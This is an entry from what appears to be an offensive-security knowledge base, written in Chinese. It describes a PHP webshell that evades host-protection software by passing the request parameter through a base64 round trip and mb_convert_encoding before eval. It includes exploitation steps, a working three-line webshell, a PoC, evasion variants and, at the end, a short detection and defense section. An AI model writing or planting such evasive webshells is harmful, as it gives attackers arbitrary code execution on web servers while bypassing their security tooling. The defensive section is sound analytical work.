---
id: web-php-rce-webshell-mb-convert-encoding-eval-taint-evasion
title: PHP WebShell 免杀：eval 参数经 base64 往返 + mb_convert_encoding 编码转换中转，打断主机防护对「外部可控」的判定
type: scenario
domain: web
path: web/php/rce
technique: mb-convert-encoding-eval-taint-tracking-evasion
tags:
- php
- webshell
- av-evasion
- eval
- mb-convert-encoding
- taint-tracking
- host-protection
- base64
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1531
  verified_at: '2026-12-22T12:53:53+08:00'
  notes: 已对照原文核对：常量参数 eval 不拦、外部可控拦截的判据，base64_decode(base64_encode(请求参数)) 与 mb_convert_encoding 转 GBK 的三行写法、固定载荷 base64 解码为 phpinfo()、UTF-16BE/LE 每字符两字节的说明均与原文一致；产品名已匿名化；原文图片为空链接未能核对截图；未设置受影响版本。
url: /docs/web/php/rce/web-php-rce-webshell-mb-convert-encoding-eval-taint-evasion/
draft: false
kb_aliases:
- mb_convert_encoding eval 免杀
- eval 外部可控绕过
- 编码转换绕过主机防护
- base64 往返 eval 免杀
- eval 可控性追踪绕过
- 主机防护 eval 拦截绕过
---

## 一句话结论

主机防护软件对 `eval` 一类函数的拦截以「参数是否外部可控」为判据；把请求参数经 base64 编解码往返、再经 `mb_convert_encoding()` 编码转换后传给 `eval`，即可打断它对「外部可控」的判定而放行，PHP 侧对 ASCII 载荷字节不变、仍正常执行任意代码。

## 原理

- **拦截判据**：原文实测，主机防护对 `$str=1; @eval($str);`（常量参数）不拦，对可追溯到请求输入（`$_POST` 等）的 `eval` 参数则拦截——即以「参数是否外部可控」为主要判据，而不是只看 `eval` 字面量。
- **中转打断可控性判定**：`$str = base64_decode(base64_encode($_POST['a'])); $str1 = mb_convert_encoding($str, "GBK"); @eval($str1);` 中，`$str1` 经过多个函数调用后才到达 `eval`，防护的「外部可控」判定在函数调用处失效，不再认定它是外部输入，`eval` 被放行；原文对多款国产主机防护实测均生效。原文未披露各产品内部实现，从测试现象看判据是源码/数据流层面的可控性，而不是 eval 实参的内容本身。
- **编码转换的双重作用**：
  - `mb_convert_encoding($str, "GBK")` 在源为 UTF-8/ASCII 时对 ASCII 字节不变，因此本例的绕过效果来自「经过一次编码转换函数」本身（打断判定），而不是内容变形；
  - 原文同时演示了 `mb_convert_encoding` 转到 UTF-16BE/UTF-16LE 时每个字符占两个字节（含 NUL 字节），说明该函数也能把代码字符串的字节形态整体改写，可作为内容层变形的备用手段。
- **为什么成立**：运行时防护对「外部可控」的判断依赖对请求输入的传播追踪，而 PHP 的函数调用（base64 编解码、`mb_convert_encoding` 等）是常见的追踪断点；同时 `mb_convert_encoding` 是合法内置函数、`eval` 是语言构造器，中转不改变最终执行语义。

## 触发条件

- PHP 站点存在文件写入点（上传、写入、包含等），可植入 webshell 并被 Web 访问；
- 主机防护为运行时 hook `eval`/`assert` 且以「外部可控」为主要判据（原文实测多款国产主机防护软件）；
- 请求参数可控；payload 以 ASCII 为主（若转成 GBK 以外的编码如 UTF-16，需要保证转换后的字节仍是合法可执行的 PHP 代码）；
- PHP 启用 mbstring 扩展（`mb_convert_encoding` 可用）。

## 利用步骤

1. 基线：确认 `<?php @eval($_POST['a']);?>` 被拦，而 `<?php $str=1; @eval($str);?>` 不拦，判断防护判据是「外部可控」。
2. 写马（三行）：

   ```php
   <?php
   $str  = base64_decode(base64_encode($_POST['a']));   // 或 base64_decode("固定 base64 串")
   $str1 = mb_convert_encoding($str, "GBK");
   @eval($str1);
   ?>
   ```

3. 请求 `a=phpinfo();` 等验证执行；原文以 `$str=base64_decode("cGhwaW5mbygpOw==");`（即 `phpinfo();`）做固定载荷验证。
4. 需要字节层变形时把目标编码换成 `UTF-16BE`/`UTF-16LE` 等（每个字符两字节），并确认 eval 能接受转换后的内容。

## PoC

```php
<?php
// 外部可控载荷：$str = base64_decode(base64_encode($_POST['a']));
$str  = base64_decode("cGhwaW5mbygpOw==");   // phpinfo();
$str1 = mb_convert_encoding($str, "GBK");
@eval($str1);
```

## 变体与关联

- 变体：base64 往返可换成其他不改变 ASCII 字节的函数调用；`mb_convert_encoding` 的目标编码可换成 UTF-16BE/LE 等做字节变形；
- 变体：原文另建议「间接利用程序自身做后门」（利用 404 页面、在正常代码已有的 GET/POST/Cookie 取值处用 `$a($b)` 变量函数、ADS 流、`.user.ini`），仅给思路未给实证，不单独立卡；
- 关联：[[web-php-rce-webshell-substr-split-concat-eval-dshield-evasion]]（同为打断 eval 参数与用户输入之间的追踪，但对象是静态查杀 D盾、手段是 substr 切片拼接）；[[web-php-rce-webshell-variable-tracking-initial-constant-eval-evasion]]（静态变量追踪被函数返回值覆盖）；[[web-php-rce-webshell-simulated-taint-eval-differential]]（模拟污点引擎求值差异）；
- 边界：防护若升级为过程间污点追踪或直接按内容特征拦截 eval 实参，该写法会失效；非 ASCII payload 经 GBK 转换会改变字节，需另行确认。

## 检测与防御

- 运行时防护对 `eval`/`assert` 等 sink 做跨函数的污点传播追踪（过程间分析），或对 eval 的实参做内容特征/模拟执行检测；
- 对 `mb_convert_encoding`、`base64_encode/decode` 等可打断追踪的函数调用链保持传播；
- 文件层：webshell 静态查杀 + 行为监控（PHP 进程执行异常代码、写入点审计）；
- 最小权限：限制 Web 目录写权限与出站；`eval` 是语言构造器无法用 disable_functions 禁用，需靠上述运行时与文件层手段。
